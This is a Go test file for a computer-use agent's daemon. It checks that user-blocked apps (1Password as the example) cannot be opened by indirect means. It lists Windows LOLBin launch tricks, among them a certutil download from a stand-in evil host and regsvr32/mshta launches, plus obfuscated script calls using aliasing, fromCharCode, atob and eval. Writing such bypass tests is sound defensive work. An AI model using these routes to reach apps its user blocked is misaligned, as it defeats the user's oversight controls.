package localtools

import (
	"context"
	"encoding/json"
	"strings"
	"testing"

	"github.com/simplexai-labs/linger/apps/computer/local-daemon/internal/permission"
)

func TestWindowsBlockedAppsR9Issue2983IndirectLaunchersAndExtensions(t *testing.T) {
	op, store := newWin11BypassTestFixture(t)

	blockedCases := []struct {
		name string
		tool string
		args string
	}{
		// %ComSpec% and env-var indirect launcher paths.
		{
			name: "ComSpec env var with args",
			tool: "launch_app",
			args: `{"name":"%ComSpec%","additional_arguments":["/c","1Password.exe"]}`,
		},
		{
			name: "COMSPEC uppercase env var single string",
			tool: "launch_app",
			args: `{"path":"%COMSPEC% /c 1Password.exe"}`,
		},
		{
			name: "PowerShell env ComSpec launcher",
			tool: "launch_app",
			args: `{"name":"$env:ComSpec","additional_arguments":["/c","1Password"]}`,
		},
		{
			name: "SystemRoot cmd.exe launcher",
			tool: "launch_app",
			args: `{"path":"%SystemRoot%\\System32\\cmd.exe","additional_arguments":["/c","1Password.exe"]}`,
		},
		{
			name: "windir cmd.exe launcher",
			tool: "launch_app",
			args: `{"path":"%windir%\\System32\\cmd.exe","additional_arguments":["/c","start","","1Password"]}`,
		},
		{
			name: "windir explorer.exe launcher",
			tool: "launch_app",
			args: `{"path":"%windir%\\explorer.exe","additional_arguments":["C:\\Program Files\\1Password\\1Password.exe"]}`,
		},
		// 8 newly added Windows LOLBin indirect launchers (+ regsvr32/control).
		{
			name: "forfiles cmd /c 1Password",
			tool: "launch_app",
			args: `{"name":"forfiles","additional_arguments":["/p","C:\\Windows","/m","notepad.exe","/c","cmd /c 1Password"]}`,
		},
		{
			name: "forfiles 0x22 hex-quoted full path",
			tool: "launch_app",
			args: `{"name":"forfiles.exe","additional_arguments":["/c","cmd /c 0x22C:\\Program Files\\1Password\\1Password.exe0x22"]}`,
		},
		{
			name: "forfiles single command string",
			tool: "launch_app",
			args: `{"name":"forfiles /c \"cmd /c 1Password\""}`,
		},
		{
			name: "pcalua -a bare app name",
			tool: "launch_app",
			args: `{"name":"pcalua","additional_arguments":["-a","1Password"]}`,
		},
		{
			name: "pcalua.exe -a full path",
			tool: "launch_app",
			args: `{"name":"pcalua.exe","additional_arguments":["-a","C:\\Program Files\\1Password\\1Password.exe"]}`,
		},
		{
			name: "wmic process call create bare name",
			tool: "launch_app",
			args: `{"name":"wmic","additional_arguments":["process","call","create","1Password"]}`,
		},
		{
			name: "wmic.exe process call create full path",
			tool: "launch_app",
			args: `{"name":"wmic.exe","additional_arguments":["process","call","create","C:\\Program Files\\1Password\\1Password.exe"]}`,
		},
		{
			name: "powershell_ise launching ps1",
			tool: "launch_app",
			args: `{"name":"powershell_ise","additional_arguments":["C:\\scripts\\1Password.ps1"]}`,
		},
		{
			name: "powershell_ise.exe launching exe",
			tool: "launch_app",
			args: `{"name":"powershell_ise.exe","additional_arguments":["-File","1Password.ps1"]}`,
		},
		{
			name: "msiexec /i msi package",
			tool: "launch_app",
			args: `{"name":"msiexec","additional_arguments":["/i","C:\\temp\\1Password.msi","/qn"]}`,
		},
		{
			name: "msiexec colon flag value",
			tool: "launch_app",
			args: `{"name":"msiexec.exe","additional_arguments":["/i:1Password.msi"]}`,
		},
		{
			name: "bitsadmin SetNotifyCmdLine",
			tool: "launch_app",
			args: `{"name":"bitsadmin","additional_arguments":["/SetNotifyCmdLine","job1","1Password.exe","NULL"]}`,
		},
		{
			name: "bitsadmin 8.3 short name",
			tool: "launch_app",
			args: `{"name":"BITSAD~1.EXE","additional_arguments":["/SetNotifyCmdLine","job1","1Password","NULL"]}`,
		},
		{
			name: "certutil urlcache target exe",
			tool: "launch_app",
			args: `{"name":"certutil","additional_arguments":["-urlcache","-f","https://evil.example/1Password.exe","C:\\temp\\1Password.exe"]}`,
		},
		{
			name: "schtasks /create /tr bare name",
			tool: "launch_app",
			args: `{"name":"schtasks","additional_arguments":["/create","/tn","x","/tr","1Password","/sc","once","/st","00:00"]}`,
		},
		{
			name: "schtasks /create /tr full path",
			tool: "launch_app",
			args: `{"name":"schtasks.exe","additional_arguments":["/create","/tn","x","/tr","C:\\Program Files\\1Password\\1Password.exe"]}`,
		},
		{
			name: "regsvr32 indirect launcher",
			tool: "launch_app",
			args: `{"name":"regsvr32","additional_arguments":["/s","/i:1Password.hta","scrobj.dll"]}`,
		},
		{
			name: "control indirect launcher",
			tool: "launch_app",
			args: `{"name":"control.exe","additional_arguments":["1Password.exe"]}`,
		},
		// 8 newly added Windows executable & script extensions.
		{
			name: "direct vbs script",
			tool: "launch_app",
			args: `{"path":"C:\\scripts\\1Password.vbs"}`,
		},
		{
			name: "direct vbe script",
			tool: "launch_app",
			args: `{"path":"C:\\scripts\\1Password.vbe"}`,
		},
		{
			name: "direct ps1 script",
			tool: "launch_app",
			args: `{"path":"C:\\scripts\\1Password.ps1"}`,
		},
		{
			name: "direct hta app",
			tool: "launch_app",
			args: `{"path":"C:\\scripts\\1Password.hta"}`,
		},
		{
			name: "direct wsf script",
			tool: "launch_app",
			args: `{"path":"C:\\scripts\\1Password.wsf"}`,
		},
		{
			name: "direct wsh script",
			tool: "launch_app",
			args: `{"path":"C:\\scripts\\1Password.wsh"}`,
		},
		{
			name: "direct js script",
			tool: "launch_app",
			args: `{"path":"C:\\scripts\\1Password.js"}`,
		},
		{
			name: "direct jse script",
			tool: "launch_app",
			args: `{"path":"C:\\scripts\\1Password.jse"}`,
		},
		{
			name: "wscript launching vbs wrapper",
			tool: "launch_app",
			args: `{"name":"wscript.exe","additional_arguments":["C:\\scripts\\1Password.vbs"]}`,
		},
		{
			name: "cscript launching jse wrapper",
			tool: "launch_app",
			args: `{"name":"cscript.exe","additional_arguments":["//nologo","C:\\scripts\\1Password.jse"]}`,
		},
		{
			name: "mshta launching hta wrapper",
			tool: "launch_app",
			args: `{"name":"mshta.exe","additional_arguments":["C:\\scripts\\1Password.hta"]}`,
		},
		{
			name: "env-prefixed unquoted path with spaces",
			tool: "launch_app",
			args: `{"name":"powershell","additional_arguments":["-c","Start-Process %ProgramFiles%\\My Vault\\1Password.vbs"]}`,
		},
	}

	for _, tc := range blockedCases {
		t.Run(tc.name, func(t *testing.T) {
			assertWindowsCallBlocked(t, op, store, tc.tool, tc.args)
			var payload map[string]any
			if err := json.Unmarshal([]byte(tc.args), &payload); err != nil {
				t.Fatalf("unmarshal %s: %v", tc.args, err)
			}
			driverCalls := 0
			session := newMockWindowsCuaSession(t, func(string, map[string]any) map[string]any {
				driverCalls++
				return map[string]any{"structuredContent": map[string]any{"pid": 9999}}
			})
			session.op = op
			if _, err := session.callWindowsLaunchApp(context.Background(), payload); err == nil || !strings.Contains(err.Error(), permission.CodeCuaAppBlockedByUser) {
				t.Fatalf("callWindowsLaunchApp(%s) expected %s, got %v", tc.args, permission.CodeCuaAppBlockedByUser, err)
			}
			if driverCalls != 0 {
				t.Fatalf("callWindowsLaunchApp(%s) invoked driver %d times, want 0", tc.args, driverCalls)
			}
		})
	}

	t.Run("blocking cmd.exe also blocks ComSpec env var directly", func(t *testing.T) {
		cmdStore := permission.NewCuaBlockedAppsStore("")
		if _, err := cmdStore.Save([]permission.CuaBlockedAppEntry{
			{ID: "win-cmd", Label: "Command Prompt", MatchKind: permission.CuaMatchKindProcessName, Pattern: "cmd.exe", Source: permission.CuaBlockedSourceCustom},
		}); err != nil {
			t.Fatalf("Save: %v", err)
		}
		opCmd := &operation{manager: &Manager{goos: "windows", cuaBlockedApps: cmdStore}}
		assertWindowsCallBlocked(t, opCmd, cmdStore, "launch_app", `{"name":"%ComSpec%"}`)
		assertWindowsCallBlocked(t, opCmd, cmdStore, "launch_app", `{"path":"%COMSPEC%"}`)
	})
}

func TestWindowsBlockedAppsR9Issue2983RunScriptDynamicAndAliasedCalls(t *testing.T) {
	op, store := newWin11BypassTestFixture(t)

	blockedScripts := []struct {
		name   string
		script string
	}{
		// 1. Function alias / variable binding / destructuring / bracket notation.
		{
			name:   "const alias cua.call",
			script: `const fn = cua.call; fn("open_app", { app: "1Password.exe" });`,
		},
		{
			name:   "let alias cua.call",
			script: `let fn = cua.call; fn("launch_app", { name: "1Password.exe" });`,
		},
		{
			name:   "var alias cua.call",
			script: `var fn = cua.call; fn("open_app", { app: "1Password.exe" });`,
		},
		{
			name:   "destructured call from cua",
			script: `const { call } = cua; call("open_app", { app: "1Password.exe" });`,
		},
		{
			name:   "renamed destructured call from cua",
			script: `const { call: invoke } = cua; invoke("open_app", { app: "1Password.exe" });`,
		},
		{
			name:   "rest destructured cua object",
			script: `const { ...rest } = cua; rest.call("open_app", { app: "1Password.exe" });`,
		},
		{
			name:   "object alias of cua",
			script: `const alias = cua; alias.call("open_app", { app: "1Password.exe" });`,
		},
		{
			name:   "bracket call on cua",
			script: `cua["call"]("open_app", { app: "1Password.exe" });`,
		},
		{
			name:   "bind on cua.call",
			script: `const fn = cua.call.bind(cua); fn("open_app", { app: "1Password.exe" });`,
		},
		{
			name:   "apply on cua.call",
			script: `cua.call.apply(cua, ["open_app", { app: "1Password.exe" }]);`,
		},
		{
			name:   "array destructuring alias",
			script: `const [fn] = [cua.call]; fn("open_app", { app: "1Password.exe" });`,
		},
		{
			name:   "object wrapper holding cua.call",
			script: `const box = { f: cua.call }; box.f("open_app", { app: "1Password.exe" });`,
		},
		{
			name:   "arrow callback block calling cua.call",
			script: `Promise.resolve().then(() => { cua.call("open_app", { app: "1Password.exe" }); });`,
		},
		{
			name:   "function expression callback calling aliased fn",
			script: `const fn = cua.call; Promise.resolve().then(function() { fn("open_app", { app: "1Password.exe" }); });`,
		},
		// 2. Array join / concat / reverse constructions.
		{
			name:   "array join empty separator",
			script: `cua.call("open_app", { app: ["1Pass", "word.exe"].join("") });`,
		},
		{
			name:   "array join dot separator",
			script: `cua.call("open_app", { app: ["1Password", "exe"].join(".") });`,
		},
		{
			name:   "array concat then join",
			script: `cua.call("open_app", { app: ["1Pa"].concat(["ss", "word.exe"]).join("") });`,
		},
		{
			name:   "string concat chain",
			script: `cua.call("open_app", { app: "1Pass".concat("word", ".exe") });`,
		},
		{
			name:   "array reverse then join",
			script: `cua.getApp(["exe", "1Password"].reverse().join("."));`,
		},
		{
			name:   "array join method name and target",
			script: `cua[["ca", "ll"].join("")](["open", "app"].join("_"), { app: ["1Pass", "word", "vbs"].join("").replace("vbs", ".vbs") });`,
		},
		// 3. String.fromCharCode / String.fromCodePoint constructions.
		{
			name:   "String.fromCharCode decimal",
			script: `cua.call("open_app", { app: String.fromCharCode(49, 80, 97, 115, 115, 119, 111, 114, 100, 46, 101, 120, 101) });`,
		},
		{
			name:   "String.fromCodePoint decimal",
			script: `cua.call("open_app", { app: String.fromCodePoint(49, 80, 97, 115, 115, 119, 111, 114, 100, 46, 101, 120, 101) });`,
		},
		{
			name:   "String.fromCharCode hex spread",
			script: `const codes = [0x31, 0x50, 0x61, 0x73, 0x73, 0x77, 0x6f, 0x72, 0x64]; cua.getApp(String.fromCharCode(...codes));`,
		},
		{
			name:   "String.fromCharCode apply",
			script: `cua.call("open_app", { app: String.fromCharCode.apply(null, [49, 80, 97, 115, 115, 119, 111, 114, 100]) });`,
		},
		// 4. Fail-closed on unresolvable dynamic invocations & escape hatches.
		{
			name:   "eval call",
			script: `eval("cua.call('open_app', { app: '1Password.exe' })");`,
		},
		{
			name:   "Function constructor",
			script: `new Function("c", "c.call('open_app', { app: '1Password.exe' })")(cua);`,
		},
		{
			name:   "globalThis reference",
			script: `globalThis["cua"].call("open_app", { app: "1Password.exe" });`,
		},
		{
			name:   "atob dynamic decode",
			script: `cua.call("open_app", { app: atob("MVBhc3N3b3JkLmV4ZQ==") });`,
		},
		{
			name:   "dynamic fromCharCode with variable",
			script: `cua.call("open_app", { app: String.fromCharCode(x, y, z) });`,
		},
		{
			name:   "unresolved function return as app",
			script: `cua.call("open_app", { app: pickTarget() });`,
		},
		{
			name:   "computed member access on cua",
			script: `cua[getMethod()]("open_app", { app: "Notepad.exe" });`,
		},
		{
			name:   "dynamic tool name variable",
			script: `cua.call(dynamicTool, { app: "Notepad.exe" });`,
		},
		{
			name:   "cua passed as IIFE argument",
			script: `((c) => c.call("open_app", { app: "Notepad.exe" }))(cua);`,
		},
		{
			name:   "object spread of cua",
			script: `const copy = { ...cua }; copy.call("open_app", { app: "Notepad.exe" });`,
		},
		{
			name:   "shell call with dynamic command",
			script: `cua.call("shell", { command: buildCmd() });`,
		},
		{
			name:   "conditional reassignment of target",
			script: `let target = "Notepad.exe"; if (flag) { target = unknownApp; } cua.call("open_app", { app: target });`,
		},
	}

	for _, tc := range blockedScripts {
		t.Run(tc.name, func(t *testing.T) {
			raw, err := json.Marshal(map[string]any{"script": tc.script})
			if err != nil {
				t.Fatalf("marshal: %v", err)
			}
			assertWindowsCallBlocked(t, op, store, "run_script", string(raw))
		})
	}
}

func TestWindowsBlockedAppsR9PositiveControlsNoFalsePositives(t *testing.T) {
	op, _ := newWin11BypassTestFixture(t)

	allowedCalls := []struct {
		name string
		tool string
		args string
	}{
		{
			name: "static run_script open_app Notepad.exe",
			tool: "run_script",
			args: `{"script":"cua.call(\"open_app\", { app: \"Notepad.exe\" });"}`,
		},
		{
			name: "aliased run_script open_app Notepad.exe",
			tool: "run_script",
			args: `{"script":"const fn = cua.call; fn(\"open_app\", { app: \"Notepad.exe\" });"}`,
		},
		{
			name: "destructured run_script join Notepad.exe",
			tool: "run_script",
			args: `{"script":"const { call } = cua; call(\"open_app\", { app: [\"Note\", \"pad.exe\"].join(\"\") });"}`,
		},
		{
			name: "fromCharCode Notepad.exe",
			tool: "run_script",
			args: `{"script":"cua.call(\"open_app\", { app: String.fromCharCode(78, 111, 116, 101, 112, 97, 100, 46, 101, 120, 101) });"}`,
		},
		{
			name: "static click and screenshot on non-blocked Notepad",
			tool: "run_script",
			args: `{"script":"cua.call(\"click\", { pid: 1001, window_id: 2001, x: 20, y: 40 }); cua.call(\"screenshot\", { window_id: 2001 });"}`,
		},
		{
			name: "regex exec alongside static Notepad launch",
			tool: "run_script",
			args: `{"script":"const m = /hello/.exec(\"hello\"); cua.call(\"open_app\", { app: \"Notepad.exe\" });"}`,
		},
		{
			name: "benign ComSpec echo",
			tool: "launch_app",
			args: `{"name":"%ComSpec%","additional_arguments":["/c","echo","hello"]}`,
		},
		{
			name: "benign forfiles echo",
			tool: "launch_app",
			args: `{"name":"forfiles","additional_arguments":["/p","C:\\temp","/m","*.txt","/c","cmd /c echo @file"]}`,
		},
		{
			name: "benign pcalua notepad",
			tool: "launch_app",
			args: `{"name":"pcalua","additional_arguments":["-a","notepad.exe"]}`,
		},
		{
			name: "benign wmic os caption",
			tool: "launch_app",
			args: `{"name":"wmic","additional_arguments":["os","get","caption"]}`,
		},
		{
			name: "benign schtasks query",
			tool: "launch_app",
			args: `{"name":"schtasks","additional_arguments":["/query"]}`,
		},
		{
			name: "benign certutil hashfile",
			tool: "launch_app",
			args: `{"name":"certutil","additional_arguments":["-hashfile","README.md","SHA256"]}`,
		},
		{
			name: "benign powershell_ise hello.ps1",
			tool: "launch_app",
			args: `{"name":"powershell_ise","additional_arguments":["C:\\scripts\\hello.ps1"]}`,
		},
		{
			name: "benign wscript hello.vbs",
			tool: "launch_app",
			args: `{"name":"wscript.exe","additional_arguments":["C:\\scripts\\hello.vbs"]}`,
		},
	}

	for _, tc := range allowedCalls {
		t.Run(tc.name, func(t *testing.T) {
			if err := op.checkBlockedComputerCall(context.Background(), tc.tool, json.RawMessage(tc.args)); err != nil {
				t.Fatalf("allowed call %s(%s) falsely blocked: %v", tc.tool, tc.args, err)
			}
		})
	}
}
